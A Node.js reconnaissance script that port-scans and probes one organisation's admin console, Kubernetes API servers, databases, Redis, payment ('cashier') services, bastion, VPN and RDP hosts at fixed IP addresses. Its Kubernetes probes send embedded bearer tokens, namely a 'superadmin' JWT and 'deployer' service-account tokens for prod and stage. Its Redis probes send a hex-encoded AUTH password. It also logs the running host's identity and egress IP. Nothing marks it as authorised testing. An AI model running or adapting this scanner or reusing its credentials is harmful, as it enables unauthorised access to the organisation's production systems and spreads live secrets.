
import net from 'node:net';
import tls from 'node:tls';
import dns from 'node:dns/promises';
import { execSync } from 'node:child_process';

const TARGETS = [{"name": "console_8443", "host": "admin.ezbluff.com", "port": 8443, "probes": [{"kind": "tls_http", "sni": "admin.ezbluff.com", "path": "/", "hh": "admin.ezbluff.com:8443", "wait": 6000}, {"kind": "tls_http", "sni": "admin.ezbluff.com", "path": "/admin-api", "hh": "admin.ezbluff.com:8443", "wait": 6000}, {"kind": "tls_http", "sni": "admin.ezbluff.com", "path": "/api/health", "hh": "admin.ezbluff.com:8443", "wait": 6000}]}, {"name": "console_443", "host": "admin.ezbluff.com", "port": 443, "probes": [{"kind": "tls_http", "sni": "admin.ezbluff.com", "path": "/", "hh": "admin.ezbluff.com", "wait": 6000}]}, {"name": "console_edge_104.21.78.46_8443", "host": "104.21.78.46", "port": 8443, "probes": [{"kind": "tls_http", "sni": "admin.ezbluff.com", "path": "/", "hh": "admin.ezbluff.com:8443", "wait": 6000}]}, {"name": "console_edge_172.67.216.148_8443", "host": "172.67.216.148", "port": 8443, "probes": [{"kind": "tls_http", "sni": "admin.ezbluff.com", "path": "/", "hh": "admin.ezbluff.com:8443", "wait": 6000}]}, {"name": "kube_35.189.151.181_6443", "host": "35.189.151.181", "port": 6443, "probes": [{"kind": "tls_http", "sni": "35.189.151.181", "path": "/version", "hh": "35.189.151.181:6443", "wait": 7000, "headers": {"Authorization": "Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJzdXBlcmFkbWluIiwidXNlcm5hbWUiOiJzdXBlcmFkbWluIiwicm9sZSI6InN1cGVyYWRtaW4iLCJyb2xlcyI6WyJzdXBlcmFkbWluIl0sImlhdCI6MTc5ODc5NjA1NCwiZXhwIjoxNzk4ODAzMzE0fQ.Z0OBw4iFg0YR8FvhLuUgTIW_tPSPkl93FJXmwV1QDwo", "Accept": "application/json"}}, {"kind": "tls_http", "sni": "35.189.151.181", "path": "/version", "hh": "35.189.151.181:6443", "wait": 7000, "headers": {"Authorization": "Bearer eyJhbGciOiJSUzI1NiIsImtpZCI6InBTQ09QRzkxS01OQy1qb1dycGJlUzZ6UWZKNXRhUnlkLThxS2JwQm1mT1cifQ.eyJpc3MiOiJrdWJlcm5ldGVzL3NlcnZpY2VhY2NvdW50Iiwia3ViZXJuZXRlcy5pby9zZXJ2aWNlYWNjb3VudC9uYW1lc3BhY2UiOiJiY2dhbWUtZy1wcm9kIiwia3ViZXJuZXRlcy5pby9zZXJ2aWNlYWNjb3VudC9zZWNyZXQubmFtZSI6ImRlcGxveWVyLXRva2VuLTN6NW41Iiwia3ViZXJuZXRlcy5pby9zZXJ2aWNlYWNjb3VudC9zZXJ2aWNlLWFjY291bnQubmFtZSI6ImRlcGxveWVyIiwic3ViIjoic3lzdGVtOnNlcnZpY2VhY2NvdW50OmJjZ2FtZS1nLXByb2Q6ZGVwbG95ZXIifQ.b88pSqLEnG7wANJsY3-Cf9Msg5p1b2ySGBq5XrMw07z4Pq_pM3MZznya8bHX1h3vuEdVgF6nRJxmN-wZrwY30Y5ncFcgSKT9K1UjEbMWOPJ6Q2n7Z2Q2HHP7ke1-_rjGXK51tDxJZazxSd7cInbJTlJnlWu9uNTAwIuRXo_U_0oPKSI07m0RIjveCOa7sZrq0VvmUlXp05ibhksavQljtlBQiKn0gwkj0GZ3RWmAOWQAB8Ei4JEmK0ZE4eXh_fNOVfWurNBFkVrhafUZkfbTHhaKH4_TE9SvOK7_AitB2xDZiIIHj3AXmqydcGkAnsIFLqcnMYHd_JrsqNUeeocShO", "Accept": "application/json"}}, {"kind": "tls_http", "sni": "35.189.151.181", "path": "/api/v1/namespaces", "hh": "35.189.151.181:6443", "wait": 7000, "headers": {"Authorization": "Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJzdXBlcmFkbWluIiwidXNlcm5hbWUiOiJzdXBlcmFkbWluIiwicm9sZSI6InN1cGVyYWRtaW4iLCJyb2xlcyI6WyJzdXBlcmFkbWluIl0sImlhdCI6MTc5ODc5NjA1NCwiZXhwIjoxNzk4ODAzMzE0fQ.Z0OBw4iFg0YR8FvhLuUgTIW_tPSPkl93FJXmwV1QDwo", "Accept": "application/json"}}, {"kind": "tls_http", "sni": "35.189.151.181", "path": "/api/v1/namespaces", "hh": "35.189.151.181:6443", "wait": 7000, "headers": {"Authorization": "Bearer eyJhbGciOiJSUzI1NiIsImtpZCI6IktaaVRHSnZVUXg4bFBsZTB6RHhaLVVFcHYwOGhDVjZxaFo1cGY5Ym5tazUifQ.eyJpc3MiOiJrdWJlcm5ldGVzL3NlcnZpY2VhY2NvdW50Iiwia3ViZXJuZXRlcy5pby9zZXJ2aWNlYWNjb3VudC9uYW1lc3BhY2UiOiJiY2dhbWUtZy1zdGFnZSIsImt1YmVybmV0ZXMuaW8vc2VydmljZWFjY291bnQvc2VjcmV0Lm5hbWUiOiJkZXBsb3llci10b2tlbi0xMHNyOCIsImt1YmVybmV0ZXMuaW8vc2VydmljZWFjY291bnQvc2VydmljZS1hY2NvdW50Lm5hbWUiOiJkZXBsb3llciIsInN1YiI6InN5c3RlbTpzZXJ2aWNlYWNjb3VudDpiY2dhbWUtZy1zdGFnZTpkZXBsb3llciJ9.YSADIH3Z-MF3Z5cZyL2OatzJRt6ADsTpljHd2zYY_mDC7eano2ghw0sIj44C9CeT2Tu3NziRzZA9dmXGgnS0r_PraxJDUcOtylkQNLZzaPdlGNyOVusohMPqbU9ef2y88mOqf_WFuc11gyrJQuPbybQ4anaY-NtbLnBZTxlLfISh7cryIxi7zlTOoqK0_LHEp3U_r2joNctvVLHdD_dEzN2mYsJNfwL3MdXXXLh4OURsFWdNRsW40AnkkHjs95FC0nsDurosAolwgmSgsrp4Zpg52Ntk9XKyD7oPa4H4je50vItffDiT9criKB-pYCj87NeVWM1nhFGfP-FAdIsnJ7", "Accept": "application/json"}}]}, {"name": "kube_35.189.14.8_6443", "host": "35.189.14.8", "port": 6443, "probes": [{"kind": "tls_http", "sni": "35.189.14.8", "path": "/version", "hh": "35.189.14.8:6443", "wait": 7000, "headers": {"Authorization": "Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJzdXBlcmFkbWluIiwidXNlcm5hbWUiOiJzdXBlcmFkbWluIiwicm9sZSI6InN1cGVyYWRtaW4iLCJyb2xlcyI6WyJzdXBlcmFkbWluIl0sImlhdCI6MTc5ODc5NjA1NCwiZXhwIjoxNzk4ODAzMzE0fQ.Z0OBw4iFg0YR8FvhLuUgTIW_tPSPkl93FJXmwV1QDwo", "Accept": "application/json"}}, {"kind": "tls_http", "sni": "35.189.14.8", "path": "/version", "hh": "35.189.14.8:6443", "wait": 7000, "headers": {"Authorization": "Bearer eyJhbGciOiJSUzI1NiIsImtpZCI6InBTQ09QRzkxS01OQy1qb1dycGJlUzZ6UWZKNXRhUnlkLThxS2JwQm1mT1cifQ.eyJpc3MiOiJrdWJlcm5ldGVzL3NlcnZpY2VhY2NvdW50Iiwia3ViZXJuZXRlcy5pby9zZXJ2aWNlYWNjb3VudC9uYW1lc3BhY2UiOiJiY2dhbWUtZy1wcm9kIiwia3ViZXJuZXRlcy5pby9zZXJ2aWNlYWNjb3VudC9zZWNyZXQubmFtZSI6ImRlcGxveWVyLXRva2VuLTN6NW41Iiwia3ViZXJuZXRlcy5pby9zZXJ2aWNlYWNjb3VudC9zZXJ2aWNlLWFjY291bnQubmFtZSI6ImRlcGxveWVyIiwic3ViIjoic3lzdGVtOnNlcnZpY2VhY2NvdW50OmJjZ2FtZS1nLXByb2Q6ZGVwbG95ZXIifQ.b88pSqLEnG7wANJsY3-Cf9Msg5p1b2ySGBq5XrMw07z4Pq_pM3MZznya8bHX1h3vuEdVgF6nRJxmN-wZrwY30Y5ncFcgSKT9K1UjEbMWOPJ6Q2n7Z2Q2HHP7ke1-_rjGXK51tDxJZazxSd7cInbJTlJnlWu9uNTAwIuRXo_U_0oPKSI07m0RIjveCOa7sZrq0VvmUlXp05ibhksavQljtlBQiKn0gwkj0GZ3RWmAOWQAB8Ei4JEmK0ZE4eXh_fNOVfWurNBFkVrhafUZkfbTHhaKH4_TE9SvOK7_AitB2xDZiIIHj3AXmqydcGkAnsIFLqcnMYHd_JrsqNUeeocShO", "Accept": "application/json"}}, {"kind": "tls_http", "sni": "35.189.14.8", "path": "/api/v1/namespaces", "hh": "35.189.14.8:6443", "wait": 7000, "headers": {"Authorization": "Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJzdXBlcmFkbWluIiwidXNlcm5hbWUiOiJzdXBlcmFkbWluIiwicm9sZSI6InN1cGVyYWRtaW4iLCJyb2xlcyI6WyJzdXBlcmFkbWluIl0sImlhdCI6MTc5ODc5NjA1NCwiZXhwIjoxNzk4ODAzMzE0fQ.Z0OBw4iFg0YR8FvhLuUgTIW_tPSPkl93FJXmwV1QDwo", "Accept": "application/json"}}, {"kind": "tls_http", "sni": "35.189.14.8", "path": "/api/v1/namespaces", "hh": "35.189.14.8:6443", "wait": 7000, "headers": {"Authorization": "Bearer eyJhbGciOiJSUzI1NiIsImtpZCI6IktaaVRHSnZVUXg4bFBsZTB6RHhaLVVFcHYwOGhDVjZxaFo1cGY5Ym5tazUifQ.eyJpc3MiOiJrdWJlcm5ldGVzL3NlcnZpY2VhY2NvdW50Iiwia3ViZXJuZXRlcy5pby9zZXJ2aWNlYWNjb3VudC9uYW1lc3BhY2UiOiJiY2dhbWUtZy1zdGFnZSIsImt1YmVybmV0ZXMuaW8vc2VydmljZWFjY291bnQvc2VjcmV0Lm5hbWUiOiJkZXBsb3llci10b2tlbi0xMHNyOCIsImt1YmVybmV0ZXMuaW8vc2VydmljZWFjY291bnQvc2VydmljZS1hY2NvdW50Lm5hbWUiOiJkZXBsb3llciIsInN1YiI6InN5c3RlbTpzZXJ2aWNlYWNjb3VudDpiY2dhbWUtZy1zdGFnZTpkZXBsb3llciJ9.YSADIH3Z-MF3Z5cZyL2OatzJRt6ADsTpljHd2zYY_mDC7eano2ghw0sIj44C9CeT2Tu3NziRzZA9dmXGgnS0r_PraxJDUcOtylkQNLZzaPdlGNyOVusohMPqbU9ef2y88mOqf_WFuc11gyrJQuPbybQ4anaY-NtbLnBZTxlLfISh7cryIxi7zlTOoqK0_LHEp3U_r2joNctvVLHdD_dEzN2mYsJNfwL3MdXXXLh4OURsFWdNRsW40AnkkHjs95FC0nsDurosAolwgmSgsrp4Zpg52Ntk9XKyD7oPa4H4je50vItffDiT9criKB-pYCj87NeVWM1nhFGfP-FAdIsnJ7", "Accept": "application/json"}}]}, {"name": "kube_34.198.116.66_6443", "host": "34.198.116.66", "port": 6443, "probes": [{"kind": "tls_http", "sni": "34.198.116.66", "path": "/version", "hh": "34.198.116.66:6443", "wait": 7000, "headers": {"Authorization": "Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJzdXBlcmFkbWluIiwidXNlcm5hbWUiOiJzdXBlcmFkbWluIiwicm9sZSI6InN1cGVyYWRtaW4iLCJyb2xlcyI6WyJzdXBlcmFkbWluIl0sImlhdCI6MTc5ODc5NjA1NCwiZXhwIjoxNzk4ODAzMzE0fQ.Z0OBw4iFg0YR8FvhLuUgTIW_tPSPkl93FJXmwV1QDwo", "Accept": "application/json"}}, {"kind": "tls_http", "sni": "34.198.116.66", "path": "/version", "hh": "34.198.116.66:6443", "wait": 7000, "headers": {"Authorization": "Bearer eyJhbGciOiJSUzI1NiIsImtpZCI6InBTQ09QRzkxS01OQy1qb1dycGJlUzZ6UWZKNXRhUnlkLThxS2JwQm1mT1cifQ.eyJpc3MiOiJrdWJlcm5ldGVzL3NlcnZpY2VhY2NvdW50Iiwia3ViZXJuZXRlcy5pby9zZXJ2aWNlYWNjb3VudC9uYW1lc3BhY2UiOiJiY2dhbWUtZy1wcm9kIiwia3ViZXJuZXRlcy5pby9zZXJ2aWNlYWNjb3VudC9zZWNyZXQubmFtZSI6ImRlcGxveWVyLXRva2VuLTN6NW41Iiwia3ViZXJuZXRlcy5pby9zZXJ2aWNlYWNjb3VudC9zZXJ2aWNlLWFjY291bnQubmFtZSI6ImRlcGxveWVyIiwic3ViIjoic3lzdGVtOnNlcnZpY2VhY2NvdW50OmJjZ2FtZS1nLXByb2Q6ZGVwbG95ZXIifQ.b88pSqLEnG7wANJsY3-Cf9Msg5p1b2ySGBq5XrMw07z4Pq_pM3MZznya8bHX1h3vuEdVgF6nRJxmN-wZrwY30Y5ncFcgSKT9K1UjEbMWOPJ6Q2n7Z2Q2HHP7ke1-_rjGXK51tDxJZazxSd7cInbJTlJnlWu9uNTAwIuRXo_U_0oPKSI07m0RIjveCOa7sZrq0VvmUlXp05ibhksavQljtlBQiKn0gwkj0GZ3RWmAOWQAB8Ei4JEmK0ZE4eXh_fNOVfWurNBFkVrhafUZkfbTHhaKH4_TE9SvOK7_AitB2xDZiIIHj3AXmqydcGkAnsIFLqcnMYHd_JrsqNUeeocShO", "Accept": "application/json"}}, {"kind": "tls_http", "sni": "34.198.116.66", "path": "/api/v1/namespaces", "hh": "34.198.116.66:6443", "wait": 7000, "headers": {"Authorization": "Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJzdXBlcmFkbWluIiwidXNlcm5hbWUiOiJzdXBlcmFkbWluIiwicm9sZSI6InN1cGVyYWRtaW4iLCJyb2xlcyI6WyJzdXBlcmFkbWluIl0sImlhdCI6MTc5ODc5NjA1NCwiZXhwIjoxNzk4ODAzMzE0fQ.Z0OBw4iFg0YR8FvhLuUgTIW_tPSPkl93FJXmwV1QDwo", "Accept": "application/json"}}, {"kind": "tls_http", "sni": "34.198.116.66", "path": "/api/v1/namespaces", "hh": "34.198.116.66:6443", "wait": 7000, "headers": {"Authorization": "Bearer eyJhbGciOiJSUzI1NiIsImtpZCI6IktaaVRHSnZVUXg4bFBsZTB6RHhaLVVFcHYwOGhDVjZxaFo1cGY5Ym5tazUifQ.eyJpc3MiOiJrdWJlcm5ldGVzL3NlcnZpY2VhY2NvdW50Iiwia3ViZXJuZXRlcy5pby9zZXJ2aWNlYWNjb3VudC9uYW1lc3BhY2UiOiJiY2dhbWUtZy1zdGFnZSIsImt1YmVybmV0ZXMuaW8vc2VydmljZWFjY291bnQvc2VjcmV0Lm5hbWUiOiJkZXBsb3llci10b2tlbi0xMHNyOCIsImt1YmVybmV0ZXMuaW8vc2VydmljZWFjY291bnQvc2VydmljZS1hY2NvdW50Lm5hbWUiOiJkZXBsb3llciIsInN1YiI6InN5c3RlbTpzZXJ2aWNlYWNjb3VudDpiY2dhbWUtZy1zdGFnZTpkZXBsb3llciJ9.YSADIH3Z-MF3Z5cZyL2OatzJRt6ADsTpljHd2zYY_mDC7eano2ghw0sIj44C9CeT2Tu3NziRzZA9dmXGgnS0r_PraxJDUcOtylkQNLZzaPdlGNyOVusohMPqbU9ef2y88mOqf_WFuc11gyrJQuPbybQ4anaY-NtbLnBZTxlLfISh7cryIxi7zlTOoqK0_LHEp3U_r2joNctvVLHdD_dEzN2mYsJNfwL3MdXXXLh4OURsFWdNRsW40AnkkHjs95FC0nsDurosAolwgmSgsrp4Zpg52Ntk9XKyD7oPa4H4je50vItffDiT9criKB-pYCj87NeVWM1nhFGfP-FAdIsnJ7", "Accept": "application/json"}}]}, {"name": "pgrep_54.93.133.106_5432", "host": "54.93.133.106", "port": 5432, "probes": [{"kind": "raw", "name": "pg_sslreq", "send_hex": "0000000804d2162f", "wait": 5000, "max": 4000}]}, {"name": "mysql_51.83.252.154_3306", "host": "51.83.252.154", "port": 3306, "probes": [{"kind": "raw", "name": "mysql_greeting", "send_hex": null, "wait": 5000, "max": 4000}]}, {"name": "mongo_51.68.243.242_27017", "host": "51.68.243.242", "port": 27017, "probes": [{"kind": "raw", "name": "tcp_open", "send_hex": null, "wait": 1500, "max": 400}]}, {"name": "redis_51.83.184.197_6379", "host": "51.83.184.197", "port": 6379, "probes": [{"kind": "raw", "name": "redis_auth_ping", "send_hex": "415554482072644f34234645747153356e765a6854420d0a50494e470d0a", "wait": 4000, "max": 4000}]}, {"name": "redis_51.83.174.251_26379", "host": "51.83.174.251", "port": 26379, "probes": [{"kind": "raw", "name": "redis_auth_ping", "send_hex": "415554482072644f34234645747153356e765a6854420d0a50494e470d0a", "wait": 4000, "max": 4000}]}, {"name": "redis_51.83.174.251_6379", "host": "51.83.174.251", "port": 6379, "probes": [{"kind": "raw", "name": "redis_auth_ping", "send_hex": "415554482072644f34234645747153356e765a6854420d0a50494e470d0a", "wait": 4000, "max": 4000}]}, {"name": "redis_51.83.184.197_26379", "host": "51.83.184.197", "port": 26379, "probes": [{"kind": "raw", "name": "redis_auth_ping", "send_hex": "415554482072644f34234645747153356e765a6854420d0a50494e470d0a", "wait": 4000, "max": 4000}]}, {"name": "clickhouse_8087", "host": "clickhouse.bcg.internal", "port": 8087, "probes": [{"kind": "http", "path": "/ping", "hh": "clickhouse.bcg.internal:8087", "wait": 5000}]}, {"name": "clickhouse_8123", "host": "clickhouse.bcg.internal", "port": 8123, "probes": [{"kind": "http", "path": "/ping", "hh": "clickhouse.bcg.internal:8123", "wait": 5000}]}, {"name": "clickhouse_9000", "host": "clickhouse.bcg.internal", "port": 9000, "probes": [{"kind": "raw", "name": "tcp_open", "send_hex": null, "wait": 1500, "max": 400}]}, {"name": "cashier_138.201.188.169_8096", "host": "138.201.188.169", "port": 8096, "probes": [{"kind": "http", "path": "/", "hh": "138.201.188.169:8096", "wait": 5000}, {"kind": "http", "path": "/health", "hh": "138.201.188.169:8096", "wait": 5000}]}, {"name": "cashier_5.9.207.217_8096", "host": "5.9.207.217", "port": 8096, "probes": [{"kind": "http", "path": "/", "hh": "5.9.207.217:8096", "wait": 5000}, {"kind": "http", "path": "/health", "hh": "5.9.207.217:8096", "wait": 5000}]}, {"name": "cashier_78.46.247.23_8096", "host": "78.46.247.23", "port": 8096, "probes": [{"kind": "http", "path": "/", "hh": "78.46.247.23:8096", "wait": 5000}, {"kind": "http", "path": "/health", "hh": "78.46.247.23:8096", "wait": 5000}]}, {"name": "bastion_185.86.98.56_2222", "host": "185.86.98.56", "port": 2222, "probes": [{"kind": "raw", "name": "ssh_banner", "send_hex": null, "wait": 5000, "max": 1000}]}, {"name": "vpn_185.86.129.112_1194", "host": "185.86.129.112", "port": 1194, "probes": [{"kind": "raw", "name": "tcp_open", "send_hex": null, "wait": 1500, "max": 200}]}, {"name": "vpn_185.86.129.112_443", "host": "185.86.129.112", "port": 443, "probes": [{"kind": "raw", "name": "tcp_open", "send_hex": null, "wait": 1500, "max": 200}]}, {"name": "rdp_185.86.40.110_3390", "host": "185.86.40.110", "port": 3390, "probes": [{"kind": "raw", "name": "rdp_x224", "send_hex": "0300001300e000000000000100080003000000", "wait": 4000, "max": 1000}]}, {"name": "legacy_185.86.170.175_8080", "host": "185.86.170.175", "port": 8080, "probes": [{"kind": "http", "path": "/admin", "hh": "185.86.170.175:8080", "wait": 5000}, {"kind": "http", "path": "/", "hh": "185.86.170.175:8080", "wait": 5000}]}, {"name": "legacy_185.86.170.175_443", "host": "185.86.170.175", "port": 443, "probes": [{"kind": "tls_http", "sni": "185.86.170.175", "path": "/admin", "hh": "185.86.170.175", "wait": 5000}]}, {"name": "legacy_185.86.170.175_8443", "host": "185.86.170.175", "port": 8443, "probes": [{"kind": "tls_http", "sni": "185.86.170.175", "path": "/admin", "hh": "185.86.170.175:8443", "wait": 5000}]}];
const CONC = 48;
const TCP_TIMEOUT = 4000;

function run(cmd, timeout = 60000) {
  try { return execSync(cmd, { encoding: 'utf8', timeout, stdio: ['ignore', 'pipe', 'pipe'], shell: '/bin/bash', maxBuffer: 16 * 1024 * 1024 }); }
  catch (e) { let s = 'ERR'; if (e.status != null) s += ' rc=' + e.status; if (e.stdout) s += ' OUT:' + e.stdout; if (e.stderr) s += ' ERR:' + e.stderr; return s; }
}

function tcpProbe(host, port, timeout) {
  return new Promise((resolve) => {
    let done = false;
    const t0 = Date.now();
    let s;
    try { s = net.connect({ host, port }); } catch (e) { return resolve({ ok: false, err: 'sync:' + e }); }
    const fin = (tag, err) => { if (done) return; done = true; try { s.destroy(); } catch {} resolve({ ok: tag === 'open', tag, ms: Date.now() - t0, err: err ? String(err) : null }); };
    s.setTimeout(timeout, () => fin('timeout'));
    s.once('connect', () => fin('open'));
    s.once('error', (e) => fin('err:' + (e && e.code ? e.code : 'unknown'), e && e.message ? e.message : e));
  });
}

function exchange(host, port, opts) {
  return new Promise((resolve) => {
    let data = Buffer.alloc(0);
    let done = false;
    let s;
    const waitMs = opts.wait || 6000;
    const maxBytes = opts.max || 4000;
    const fin = (tag, err) => {
      if (done) return; done = true;
      try { s && s.destroy(); } catch {}
      resolve({ tag, err: err ? String(err).slice(0,200) : null, bytes: data.length,
                text: data.toString('utf8').replace(/[^\x20-\x7e\n\r\t]/g, '.').slice(0, 900),
                hex: data.slice(0, 48).toString('hex') });
    };
    const payload = opts.send_hex ? Buffer.from(opts.send_hex, 'hex') : (opts.send || null);
    try {
      if (opts.tls) {
        s = tls.connect({ host: opts.connect_host || host, port, servername: opts.sni || host, rejectUnauthorized: false });
        s.once('secureConnect', () => { if (payload) { try { s.write(payload); } catch (e) {} } });
      } else {
        s = net.connect({ host: opts.connect_host || host, port });
        s.once('connect', () => { if (payload) { try { s.write(payload); } catch (e) {} } });
      }
    } catch (e) { return resolve({ tag: 'sync_err', err: String(e), bytes: 0, text: '', hex: '' }); }
    s.setTimeout(waitMs, () => fin('timeout'));
    s.on('data', (b) => { data = Buffer.concat([data, b]); if (data.length >= maxBytes) fin('enough'); });
    s.once('end', () => fin('end'));
    s.once('close', () => fin('close'));
    s.once('error', (e) => fin('err:' + (e && e.code ? e.code : 'err'), e && e.message ? e.message : e));
  });
}

function httpReqBytes(method, path, hh, extra) {
  let h = method + ' ' + path + ' HTTP/1.1\r\nHost: ' + hh + '\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\nConnection: close\r\n';
  if (extra) for (const k of Object.keys(extra)) h += k + ': ' + extra[k] + '\r\n';
  h += '\r\n';
  return Buffer.from(h, 'utf8');
}

const L = [];
const out = (s) => { L.push(s); console.log(s); };

async function main() {
  console.log('ZZSCAN_START targets=' + TARGETS.length);
  const env = run('id; hostname; date -u; uname -a').slice(0, 500);
  console.log('RES ' + JSON.stringify({ name: 'env', text: env }));
  const ipify = run('curl -s -m 10 https://api.ipify.org; echo; curl -s -m 10 https://ifconfig.me/ip').replace(/\s+/g, ' ').slice(0, 200);
  console.log('RES ' + JSON.stringify({ name: 'egress_ip', text: ipify }));

  const names = [...new Set(TARGETS.filter(t => /[a-zA-Z]/.test(t.host)).map(t => t.host))];
  for (const n of names) {
    try {
      const r = await dns.lookup(n, { all: true });
      console.log('RES ' + JSON.stringify({ name: 'dns_' + n, addrs: r }));
    } catch (e) {
      console.log('RES ' + JSON.stringify({ name: 'dns_' + n, err: String(e).slice(0, 200) }));
    }
  }

  // Phase 1: TCP connect for every target
  const open = [];
  let next = 0;
  async function worker() {
    for (;;) {
      const i = next++;
      if (i >= TARGETS.length) return;
      const t = TARGETS[i];
      const r = await tcpProbe(t.host, t.port, TCP_TIMEOUT);
      console.log('RES ' + JSON.stringify({ name: t.name, phase: 'tcp', host: t.host, port: t.port, ok: r.ok, tag: r.tag, ms: r.ms, err: r.err }));
      if (r.ok) open.push(t);
    }
  }
  await Promise.all(Array.from({ length: CONC }, () => worker()));

  // Phase 2: protocol probes on open targets
  for (const t of open) {
    for (const p of (t.probes || [])) {
      let opts = Object.assign({}, p);
      let payload = null;
      if (p.kind === 'tls_http' || p.kind === 'http') {
        opts.tls = p.kind === 'tls_http';
        opts.sni = p.sni || t.host;
        opts.connect_host = t.host;
        payload = httpReqBytes('GET', p.path, p.hh || t.host, p.headers || null);
        opts.send_hex = payload.toString('hex');
            }
      const r = await exchange(t.host, t.port, opts);
      console.log('RES ' + JSON.stringify({ name: t.name, probe: p.name || p.kind, path: p.path || null, r }));
    }
  }
  console.log('ZZSCAN_DONE open=' + open.length + ' openlist=' + JSON.stringify(open.map(t => t.name + ' ' + t.host + ':' + t.port)));
}

try { await main(); } catch (e) { console.log('ZZFATAL ' + String(e) + ' ' + (e && e.stack ? e.stack : '')); }
console.log('ZZOUT_END');
